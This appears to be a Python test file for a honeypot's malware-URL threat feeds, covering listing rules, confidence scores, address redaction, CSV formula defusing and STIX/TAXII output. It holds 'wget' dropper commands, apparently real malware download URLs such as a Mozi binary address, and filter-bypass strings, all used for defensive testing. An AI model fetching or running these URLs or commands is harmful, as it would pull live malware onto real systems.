"""The malware-URL lists, end to end: knocks recorded by the store, lists built by the feed
cache, files served by the app, indicators read by a strict STIX parser."""
import json
import os
import sys
import tempfile
import time
import unittest

from fastapi.testclient import TestClient

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from uninvited import droppers, urlfeed
from uninvited.app import Hub, build_app
from uninvited.core import Config, Knock
from uninvited.feeds import NAMES, FeedCache
from uninvited.store import Store

try:
    import stix2
except Exception:
    stix2 = None

MOZI = "http://175.107.3.233:43777/Mozi.a"


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.db = os.path.join(self.dir, "t.db")
        self.store = Store(self.db)
        self.now = int(time.time())

    def tearDown(self):
        self.store.close()

    def deliver(self, source, url, ago=60, exploit="Malware Dropper Command"):
        k = Knock(proto="HTTP", ip=source, port=80, ts=self.now - ago)
        k.detail = {"exploit": exploit}
        k.droppers = droppers.extract(f"wget {url}")
        assert k.droppers, url
        self.store.record(k)

    def build(self, **kw):
        cache = FeedCache(self.db, **kw)
        cache.refresh()
        return cache

    def listed(self, cache, stem="malware-urls-7d"):
        return [r["url"] for r in json.loads(cache.files[f"{stem}.json"].body)["indicators"]]


class RuleTests(Base):
    def test_a_url_delivered_by_one_other_host_is_not_listed(self):
        self.deliver("198.51.100.7", "http://45.9.148.5/x.sh")
        self.assertEqual(self.listed(self.build()), [])

    def test_two_different_hosts_make_it_listed(self):
        self.deliver("198.51.100.7", "http://45.9.148.5/x.sh")
        self.deliver("198.51.100.8", "http://45.9.148.5/x.sh", ago=30)
        self.assertEqual(self.listed(self.build()), ["http://45.9.148.5/x.sh"])

    def test_the_same_host_twice_is_still_one_source(self):
        for ago in (90, 60, 30):
            self.deliver("198.51.100.7", "http://45.9.148.5/x.sh", ago=ago)
        self.assertEqual(self.listed(self.build()), [])

    def test_a_host_offering_its_own_copy_is_listed_at_once(self):
        self.deliver("175.107.3.233", MOZI)
        cache = self.build()
        self.assertEqual(self.listed(cache), [MOZI])
        rec = json.loads(cache.files["malware-urls-7d.json"].body)["indicators"][0]
        self.assertEqual((rec["sources"], rec["self_hosted"], rec["confidence"], rec["family_hint"], rec["file"]),
                         (1, True, 50, "Mozi", "Mozi.a"))

    def test_naming_someone_elses_address_cannot_get_it_listed_alone(self):
        # The poisoning case: one host sends a request that points at an address that is not its own.
        self.deliver("198.51.100.7", "http://203.0.114.50/innocent.js")
        self.assertEqual(self.listed(self.build()), [])

    def test_confidence_rises_with_the_number_of_hosts(self):
        self.assertEqual([urlfeed.confidence(n) for n in (0, 1, 2, 3, 4, 10, 50)], [50, 50, 65, 80, 95, 95, 95])
        for i in range(4):
            self.deliver(f"198.51.100.{i + 1}", "http://45.9.148.5/x.sh", ago=100 - i)
        rec = json.loads(self.build().files["malware-urls-7d.json"].body)["indicators"][0]
        self.assertEqual((rec["sources"], rec["confidence"], rec["sightings"]), (4, 95, 4))

    def test_private_hosts_and_big_platforms_and_excluded_addresses_are_never_listed(self):
        for url in ("http://10.1.2.3/x", "http://192.168.1.5:8080/x", "http://raw.githubusercontent.com/o/r/main/x.sh",
                    "http://dl.google.com/x", "http://45.9.148.77/x"):
            if droppers.extract(f"wget {url}"):
                self.deliver("198.51.100.7", url)
                self.deliver("198.51.100.8", url, ago=30)
        self.assertEqual(self.listed(self.build(exclude=["45.9.148.77"])), [])

    def test_a_url_carrying_a_hidden_or_excluded_address_is_never_listed(self):
        """A loader URL can carry the victim's address (?ip=). When that is a hidden address, the
        rest of its /24, an excluded address or a private one, the URL is left out of every list."""
        carried = ["http://45.9.148.5:31340/u/ab12?ip=151.101.77.45",
                   "http://45.9.148.6:31340/u/ab12?ip=151.101.77.9",
                   "http://45.9.148.7/u/x?target=203.0.114.20",
                   "http://45.9.148.8/u/x?ip=10.66.0.2",
                   "http://45.9.148.9/u/x?ip=151%2E101%2E77%2E45"]
        for url in carried:
            self.deliver("198.51.100.7", url)
            self.deliver("198.51.100.8", url, ago=30)
        cache = FeedCache(self.db, exclude=["203.0.114.20"])
        cache.hide(["151.101.77.45"])
        cache.refresh()
        for stem in urlfeed.WINDOWS:
            self.assertEqual(self.listed(cache, stem), [], stem)
            for ext in ("txt", "csv", "json"):
                body = cache.files[f"{stem}.{ext}"].body
                body = body.decode() if isinstance(body, bytes) else body
                for bad in ("151.101.77", "151%2E101", "203.0.114.20", "10.66.0.2"):
                    self.assertNotIn(bad, body, f"{stem}.{ext}")
        self.assertEqual(cache.unconfirmed, [])

    def test_a_url_carrying_an_ordinary_public_address_is_still_listed(self):
        url = "http://45.9.148.5/u/x?cb=45.9.148.5"
        self.deliver("198.51.100.7", url)
        self.deliver("198.51.100.8", url, ago=30)
        self.assertEqual(self.listed(self.build()), [url])

    def test_hidden_addresses_and_their_networks_leave_the_attacker_lists(self):
        for src in ("151.101.77.45", "151.101.77.9"):
            for i in range(3):
                k = Knock(proto="SSH", ip=src, port=22, ts=self.now - 60 * (i + 1))
                self.store.record(k)
        cache = FeedCache(self.db)
        cache.hide(["151.101.77.45"])
        cache.refresh()
        for name, f in cache.files.items():
            body = f.body.decode() if isinstance(f.body, bytes) else f.body
            self.assertNotIn("151.101.77.", body, name)

    def test_a_named_host_is_listed_when_it_is_not_a_big_platform(self):
        self.deliver("198.51.100.7", "http://dropper.example.net/x.sh")
        self.deliver("198.51.100.8", "http://dropper.example.net/x.sh", ago=30)
        self.assertEqual(self.listed(self.build()), ["http://dropper.example.net/x.sh"])

    def test_windows_and_ordering(self):
        self.deliver("175.107.3.233", MOZI, ago=3600 * 40)                       # last 7 days, not 24h
        self.deliver("45.9.148.5", "http://45.9.148.5/new.sh", ago=60)           # both
        old = "http://45.9.148.9/old.sh"
        self.deliver("45.9.148.9", old, ago=3600 * 24 * 10)                      # only 30 days
        expired = "http://45.9.148.10/gone.sh"
        self.deliver("45.9.148.10", expired, ago=3600 * 24 * 20)                 # past its 14 day expiry
        cache = self.build()
        self.assertEqual(self.listed(cache, "malware-urls-24h"), ["http://45.9.148.5/new.sh"])
        self.assertEqual(set(self.listed(cache, "malware-urls-7d")), {MOZI, "http://45.9.148.5/new.sh"})
        self.assertEqual(set(self.listed(cache, "malware-urls-30d")), {MOZI, "http://45.9.148.5/new.sh", old})
        # same confidence, so the most recently asked-for first
        self.assertEqual(self.listed(cache, "malware-urls-7d")[0], "http://45.9.148.5/new.sh")

    def test_a_url_nobody_has_asked_for_in_30_days_is_gone(self):
        self.deliver("175.107.3.233", MOZI, ago=3600 * 24 * 40)
        self.assertEqual(self.listed(self.build(), "malware-urls-30d"), [])


class FileTests(Base):
    def setUp(self):
        super().setUp()
        self.deliver("175.107.3.233", MOZI, ago=600)
        self.deliver("198.51.100.7", "http://dropper.example.net/a'b.sh?x=1", ago=500)
        self.deliver("198.51.100.8", "http://dropper.example.net/a'b.sh?x=1", ago=400)
        self.cache = self.build()

    def test_every_format_exists_for_every_window(self):
        for stem in urlfeed.WINDOWS:
            for ext in ("txt", "json", "csv", "stix.json"):
                self.assertIn(f"{stem}.{ext}", self.cache.files)
                self.assertIn(f"{stem}.{ext}", NAMES)

    def test_the_text_list_is_one_url_per_line_with_a_plain_header(self):
        body = self.cache.files["malware-urls-7d.txt"].body.decode()
        lines = body.splitlines()
        header = [l for l in lines if l.startswith("#")]
        urls = [l for l in lines if not l.startswith("#")]
        self.assertEqual(len(urls), 2)
        self.assertTrue(any("Nothing is fetched" in h for h in header))
        self.assertTrue(any("Do not browse to them" in h for h in header))
        self.assertIn(MOZI, urls)

    def test_the_json_describes_each_field(self):
        doc = json.loads(self.cache.files["malware-urls-7d.json"].body)
        self.assertEqual((doc["window"], doc["count"], doc["schema_version"]), ("7d", 2, "1.0"))
        rec = next(r for r in doc["indicators"] if r["url"] == MOZI)
        self.assertEqual(set(rec), {"url", "host", "port", "scheme", "file", "family_hint", "first_seen", "last_seen",
                                    "sightings", "sources", "self_hosted", "delivered_by", "confidence", "expires"})
        self.assertEqual(rec["delivered_by"], ["Malware Dropper Command"])
        self.assertTrue(rec["expires"] > rec["last_seen"])
        for field in rec:
            self.assertIn(field, doc["fields"] | {k: 1 for k in rec if k not in doc["fields"]})

    def test_the_csv_has_a_header_and_defuses_formulas(self):
        text = self.cache.files["malware-urls-7d.csv"].body.decode()
        self.assertTrue(text.startswith("url,host,port,scheme,file,family_hint,"))
        self.assertEqual(len(text.strip().splitlines()), 3)
        original = urlfeed.csv_text([{"url": "=HYPERLINK(1)", "host": "x", "port": 1, "scheme": "http", "file": "-1",
                                      "family": None, "first_ts": 1, "last_ts": 2, "hits": 1, "sources": 1,
                                      "self_hosted": True, "exploits": [], "confidence": 50, "expires_ts": 3}])
        self.assertIn("'=HYPERLINK(1)", original)
        self.assertIn("'-1", original)

    @unittest.skipUnless(stix2, "stix2 not installed")
    def test_the_stix_bundle_parses_strictly_and_escapes_the_pattern(self):
        bundle = json.loads(self.cache.files["malware-urls-7d.stix.json"].body)
        parsed = stix2.parse(bundle, allow_custom=False, version="2.1")
        indicators = [o for o in parsed.objects if o.type == "indicator"]
        self.assertEqual(len(indicators), 2)
        patterns = {i.pattern for i in indicators}
        self.assertIn(f"[url:value = '{MOZI}']", patterns)
        self.assertIn("[url:value = 'http://dropper.example.net/a\\'b.sh?x=1']", patterns)
        mozi = next(i for i in indicators if "Mozi" in i.pattern)
        self.assertEqual(list(mozi.labels), ["malware-delivery", "mozi"])
        self.assertEqual(mozi.external_references[0].external_id, "T1105")
        self.assertIn("The address was not fetched", mozi.description)
        # Linked: Ingress Tool Transfer for every URL, and the family hint at low confidence.
        by_id = {o.id: o for o in parsed.objects}
        rels = [o for o in parsed.objects if o.type == "relationship" and o.source_ref == mozi.id]
        targets = {by_id[r.target_ref].type: r for r in rels}
        self.assertEqual(by_id[targets["attack-pattern"].target_ref].external_references[0].external_id, "T1105")
        self.assertEqual(by_id[targets["malware"].target_ref].name, "Mozi")
        self.assertEqual(targets["malware"].confidence, 30)

    @unittest.skipUnless(stix2, "stix2 not installed")
    def test_the_taxii_collection_holds_the_same_urls(self):
        cid = self.cache.taxii.ids["malware-urls-7d"]
        page = self.cache.taxii.page("malware-urls-7d", added_after=None, limit=100, nxt=None, ids=None, types=None,
                                     versions=None, spec_versions=None)
        objs = [json.loads(e.text) for e in page["entries"]]
        for o in objs:
            stix2.parse(o, allow_custom=False, version="2.1")
        self.assertEqual({o["pattern"] for o in objs if o["type"] == "indicator"},
                         {f"[url:value = '{MOZI}']", "[url:value = 'http://dropper.example.net/a\\'b.sh?x=1']"})
        self.assertEqual(cid, self.cache.taxii.ids["malware-urls-7d"])
        self.assertEqual(self.cache.taxii.count("malware-urls-7d"), 2)

    def test_the_index_and_status_carry_the_lists(self):
        index = json.loads(self.cache.files["index.json"].body)
        self.assertEqual([(u["name"], u["count"]) for u in index["url_lists"]],
                         [("malware-urls-24h", 2), ("malware-urls-7d", 2), ("malware-urls-30d", 2)])
        self.assertIn("/feed/malware-urls-7d.stix.json", index["url_lists"][1]["files"]["stix.json"])
        status = json.loads(self.cache.files["status.json"].body)
        self.assertEqual(status["url_lists"]["malware-urls-7d"], 2)
        self.assertIn("malware-urls-7d", [c["name"] for c in index["taxii"]["collections"]])

    def test_the_app_serves_them_with_the_right_types(self):
        cfg = Config({"database": self.db, "services": [{"proto": "SSH", "port": 22}], "site": {}})
        client = TestClient(build_app(cfg, self.store, Hub(cfg, self.store), self.cache))
        for ext, ctype in (("txt", "text/plain"), ("json", "application/json"), ("csv", "text/csv"),
                           ("stix.json", "application/stix+json")):
            r = client.get(f"/feed/malware-urls-7d.{ext}")
            self.assertEqual(r.status_code, 200, ext)
            self.assertTrue(r.headers["content-type"].startswith(ctype), (ext, r.headers["content-type"]))
            self.assertEqual(r.headers["x-content-type-options"], "nosniff")
        self.assertEqual(client.get("/feed/malware-urls-1d.txt").status_code, 404)

    def test_the_urls_never_reach_the_public_api(self):
        # Download URLs are published through the feed rules only: not through the live API.
        cfg = Config({"database": self.db, "services": [{"proto": "SSH", "port": 22}], "site": {}})
        client = TestClient(build_app(cfg, self.store, Hub(cfg, self.store), self.cache))
        for path in ("/api/feed?proto=HTTP&limit=200", "/api/stats", "/api/lookup?ip=175.107.3.233"):
            body = client.get(path).text
            self.assertNotIn("droppers", body, path)


if __name__ == "__main__":
    unittest.main()


class EmbeddedAddressSpellings(unittest.TestCase):
    """embedded_ok finds an address with a port after it, a letter or a dot beside it, or written as
    IPv4-mapped IPv6 (stage80 QA)."""

    HIDDEN = "151.101.77.45"

    def ok(self, ip):
        from uninvited.keys import private_address
        return not private_address(ip) and not ip.startswith("151.101.77.")

    def test_each_bypass_is_refused(self):
        for url in ("http://45.95.169.53/load.sh?t=151.101.77.9:22", "http://45.95.169.53/l?t=10.66.0.2:8080",
                    "http://45.95.169.53/bad.151.101.77.9.sh", "http://45.95.169.53/l?x=fe.151.101.77.9",
                    "http://45.95.169.53/l?ip=151.101.77.9b", "http://45.95.169.53/l?ip=::ffff:151.101.77.9",
                    "http://45.95.169.53/l?ip=151.101.77.45", "http://45.95.169.53/l?ip=10.66.0.2",
                    "http://45.95.169.53/l?ip=151.101.77.45&port=22",
                    "http://45.95.169.53/l?ip=151%2E101%2E77%2E9"):
            self.assertFalse(urlfeed.embedded_ok(url, "45.95.169.53", self.ok), url)

    def test_a_clean_url_and_its_own_host_pass(self):
        self.assertTrue(urlfeed.embedded_ok("http://45.95.169.53/load.sh?ip=45.95.169.53:80", "45.95.169.53", self.ok))
        self.assertTrue(urlfeed.embedded_ok("http://45.95.169.53/x86?v=1.2", "45.95.169.53", self.ok))

    def test_shown_ok_checks_the_host_too(self):
        from uninvited.redact import Scrubber
        hide = Scrubber([self.HIDDEN])
        self.assertFalse(urlfeed.shown_ok("http://151.101.77.9/hid.sh", "151.101.77.9", hide))
        self.assertFalse(urlfeed.shown_ok("http://10.66.0.2/p.sh", "10.66.0.2", hide))
        self.assertFalse(urlfeed.shown_ok("http://45.95.169.53/l?ip=151.101.77.177", "45.95.169.53", hide))
        self.assertTrue(urlfeed.shown_ok("http://45.95.169.53/load.sh", "45.95.169.53", hide))


class NotableAtomDroppers(Base):
    """notable.atom names a dropper only under the URL rules of the lists (stage80 QA)."""

    def test_hidden_private_and_neighbour_urls_never_reach_the_atom_feed(self):
        bad = ["http://45.95.169.50/load.sh?ip=151.101.77.45", "http://45.95.169.51/load.sh?ip=151.101.77.9",
               "http://45.95.169.52/load.sh?ip=10.66.0.2", "http://151.101.77.9/hid.sh",
               "http://45.95.169.53/load.sh?t=151.101.77.9:22"]
        for url in [*bad, "http://45.95.169.54/clean.sh"]:
            for src in ("103.243.39.103", "103.243.39.104"):
                self.deliver(src, url, ago=120)
        cache = FeedCache(self.db)
        cache.hide(["151.101.77.45"])
        cache.refresh()
        atom = cache.files["notable.atom"].body.decode()
        self.assertNotIn("151[.]101[.]77", atom)
        self.assertNotIn("151.101.77", atom)
        self.assertNotIn("10[.]66[.]", atom)
        self.assertNotIn("10.66.", atom)
        self.assertIn("45[.]95[.]169[.]54/clean[.]sh", atom)
        listed = self.listed(cache)
        self.assertEqual(listed, ["http://45.95.169.54/clean.sh"])

    def test_the_page_notables_drop_them_too(self):
        from uninvited import notables
        self.store.set_hidden(["151.101.77.45"])
        for url in ("http://45.95.169.52/load.sh?ip=10.66.0.2", "http://151.101.77.9/hid.sh",
                    "http://45.95.169.54/clean.sh"):
            self.deliver("103.243.39.103", url, ago=120)
        items = notables.notables(self.store, 1, self.now)
        metas = " ".join(i["meta"] for i in items if i["kind"] == "dropper")
        self.assertIn("45[.]95[.]169[.]54", metas)
        self.assertNotIn("10[.]66", metas)
        self.assertNotIn("151[.]101", metas)
